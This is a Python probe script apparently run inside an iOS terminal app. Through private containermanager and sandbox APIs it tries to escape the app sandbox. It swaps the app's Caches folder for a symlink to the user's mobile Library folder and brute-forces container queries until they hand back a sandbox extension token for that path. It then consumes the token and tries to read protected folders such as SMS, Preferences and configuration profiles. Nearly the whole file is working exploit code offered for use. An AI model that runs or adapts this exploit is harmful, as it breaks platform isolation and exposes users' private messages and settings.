#!/usr/bin/env python3
"""mg_probe.py v3.6 — CF2 read + bundle id + set_identifiers + APP_DATA symlink"""
import ctypes, errno, os, sys
try:
    import plistlib
except ImportError:
    plistlib = None

LIB = "/private/var/mobile/Library"
CF2 = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles/Library/ConfigurationProfiles"
CF  = "/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches/ConfigurationFiles"

cm   = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc  = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype  = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype  = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes                      = [ctypes.c_void_p]

xpc.xpc_array_create.restype        = ctypes.c_void_p
xpc.xpc_array_create.argtypes       = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype       = ctypes.c_void_p
xpc.xpc_string_create.argtypes      = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes            = [ctypes.c_void_p]

cm.container_query_create.restype                 = ctypes.c_void_p
cm.container_query_create.argtypes                = []
cm.container_query_set_class.argtypes             = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes    = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes   = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype      = ctypes.c_void_p
cm.container_query_get_single_result.argtypes     = [ctypes.c_void_p]
cm.container_query_free.argtypes                  = [ctypes.c_void_p]
cm.container_object_get_path.restype              = ctypes.c_char_p
cm.container_object_get_path.argtypes             = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype           = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes          = [ctypes.c_void_p]
cm.container_object_free.argtypes                 = [ctypes.c_void_p]

HAS_SET_IDS = hasattr(cm, 'container_query_set_identifiers')
if HAS_SET_IDS:
    cm.container_query_set_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]


def q2(klass, ids=None, part=None, flags=None, use_ids=False):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if ids is not None:
        arr = xpc.xpc_array_create(None, 0)
        for g in ids:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        if use_ids and HAS_SET_IDS:
            cm.container_query_set_identifiers(qq, arr)
        else:
            cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    if p is None:
        path = None
    elif isinstance(p, bytes):
        path = p.decode(errors="replace")
    else:
        path = ctypes.string_at(p).decode(errors="replace")
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None


def section(name):
    print("\n" + "=" * 55, flush=True)
    print(name, flush=True)
    print("=" * 55, flush=True)


def get_container_root():
    cwd = os.getcwd()
    if cwd.endswith("/Documents") or cwd.endswith("/Library") or cwd.endswith("/tmp"):
        return os.path.dirname(cwd)
    return cwd


def detect_bundle_id():
    if plistlib is None:
        return None, None
    cands = []
    exe = sys.executable
    if exe and ".app/" in exe:
        cands.append(exe[:exe.index(".app/") + 5] + "/Info.plist")
    cands.append("/private/var/containers/Bundle/Application/62FC8EC8-08DD-4D88-9BC4-470BB5E57924/LibTerm.app/Info.plist")
    for p in cands:
        if os.path.exists(p):
            try:
                with open(p, "rb") as f:
                    pl = plistlib.loads(f.read())
                bid = pl.get("CFBundleIdentifier")
                if bid:
                    return bid, p
            except Exception:
                pass
    return None, None


def try_read(p, lbl):
    try:
        with open(p, "rb") as f:
            data = f.read(200)
        print("  READ OK  %-40s (%d bytes shown)" % (lbl, len(data)), flush=True)
        return True
    except OSError as e:
        print("  READ ERR %-40s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
        return False


print("=" * 60, flush=True)
print("v3.6 — CF2 read + set_identifiers + APP_DATA symlink", flush=True)
print("=" * 60, flush=True)
print("HAS_SET_IDS: %s" % HAS_SET_IDS, flush=True)

section("A. CF2 (ConfigurationProfiles) — can we READ?")
if os.path.exists(CF2):
    try:
        st = os.stat(CF2)
        print("  stat OK size=%d dir=%s" % (st.st_size, os.path.isdir(CF2)), flush=True)
        try:
            entries = os.listdir(CF2)
            print("  listdir OK: %d entries" % len(entries), flush=True)
            for e in entries[:15]:
                print("    - %s" % e, flush=True)
            for e in entries[:5]:
                try_read(os.path.join(CF2, e), "CF2/" + e)
        except OSError as e:
            print("  listdir ERR errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
    except OSError as e:
        print("  stat ERR errno=%d (%s)" % (e.errno, errno.errorcode.get(e.errno, "?")), flush=True)
else:
    print("  path does not exist", flush=True)

section("A2. Other config paths")
for p, lbl in [
    ("/private/var/mobile/Library/ConfigurationProfiles", "mobile/Library/ConfigProfiles"),
    ("/private/var/mobile/Library/UserConfigurationProfiles", "mobile/Library/UserConfigProfiles"),
    ("/private/var/db/ConfigurationProfiles", "db/ConfigProfiles"),
    ("/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.configurationprofiles", "CF SystemGroup root"),
    ("/private/var/containers/Shared/SystemGroup/systemgroup.com.apple.mobilegestaltcache/Library/Caches", "MG cache dir"),
]:
    try:
        st = os.stat(p)
        print("  OK  %-45s size=%d dir=%s" % (lbl, st.st_size, os.path.isdir(p)), flush=True)
        if os.path.isdir(p):
            try:
                entries = os.listdir(p)
                print("      entries: %d -> %s" % (len(entries), entries[:5]), flush=True)
            except OSError as e:
                print("      listdir ERR errno=%d" % e.errno, flush=True)
    except OSError as e:
        print("  ERR %-45s errno=%d (%s)" % (lbl, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

section("B. Bundle id detection")
bid, plist_path = detect_bundle_id()
print("  bundle_id: %r" % bid, flush=True)
print("  plist: %r" % plist_path, flush=True)

section("C. set_identifiers + bundle id → search for APP_DATA")
if bid and HAS_SET_IDS:
    found = None
    for klass in [0, 1, 2, 3, 4, 5, 6, 7]:
        for part in [0, 1, 2, 3]:
            for flags in [0x900000001, 0x900000000]:
                p, t, e = q2(klass, [bid], part=part, flags=flags, use_ids=True)
                tl = len(t) if t else 0
                if p or tl:
                    tag = ""
                    if p and "/Data/Application/" in p:
                        tag = " ★APP_DATA"
                        if found is None:
                            found = (klass, part, p)
                    print("  class=%d part=%d flags=%s tok=%d path=%s%s" % (
                        klass, part, hex(flags), tl, p or "", tag), flush=True)
    print("\n  found APP_DATA: %s" % (found is not None), flush=True)
else:
    print("  skip: bid=%r HAS_SET_IDS=%s" % (bid, HAS_SET_IDS), flush=True)

section("D. Symlink APP_DATA/Library/Caches → mobile/Library (CORRECT PATH)")
root = get_container_root()
caches = os.path.join(root, "Library", "Caches")
bak = caches + ".probe_bak"
print("  container_root: %s" % root, flush=True)
print("  caches path:    %s" % caches, flush=True)

# Self-heal any leftover
if os.path.islink(caches):
    print("  stale symlink, healing", flush=True)
    os.unlink(caches)
    if os.path.lexists(bak):
        os.rename(bak, caches)
    else:
        os.makedirs(caches, exist_ok=True)

os.makedirs(os.path.dirname(caches), exist_ok=True)
if not os.path.exists(caches):
    os.makedirs(caches)

tok_found = None
try:
    os.rename(caches, bak)
    os.symlink(LIB, caches)
    print("  symlink installed", flush=True)

    id_sets = []
    if bid and HAS_SET_IDS:
        id_sets.append((True, [bid], "bid"))
    id_sets.append((False, ["group.libterm"], "grp"))

    for use_ids, ids, tag in id_sets:
        for klass in [1, 7]:
            for part in [0, 1, 2, 3]:
                for flags in [0x8100000000, 0x900000001, 0x900000000]:
                    p, t, e = q2(klass, ids, part=part, flags=flags, use_ids=use_ids)
                    tl = len(t) if t else 0
                    tp = [x for x in (t or "").split(";") if x.startswith("/")]
                    match = any(LIB in x for x in tp)
                    if tl > 0 or match or (p and "Library/Caches" in p and "/Documents" not in p):
                        print("  [%s] class=%d part=%d flags=%s tok=%d path=%s paths=%s%s" % (
                            tag, klass, part, hex(flags), tl, p or "", tp[:1],
                            " ★MATCH" if match else ""), flush=True)
                    if match:
                        tok_found = t
                        break
                if tok_found:
                    break
            if tok_found:
                break
        if tok_found:
            break
finally:
    if os.path.islink(caches):
        os.unlink(caches)
    if os.path.lexists(bak):
        os.rename(bak, caches)
    print("  restored", flush=True)

section("E. Consume + read test")
if tok_found:
    print("  token preview: %s..." % tok_found[:100], flush=True)
    h = libc.sandbox_extension_consume(tok_found.encode())
    print("  handle: %d" % h, flush=True)
    if h >= 0:
        for p, lbl in [(LIB, "LIB"), (LIB + "/Caches", "LIB/Caches"),
                       (LIB + "/Preferences", "LIB/Preferences"),
                       (LIB + "/SMS", "LIB/SMS"), (CF2, "CF2")]:
            try_read(p, lbl)
        libc.sandbox_extension_release(h)
        print("  released %d" % h, flush=True)
else:
    print("  no token", flush=True)

print("\n=== DONE ===", flush=True)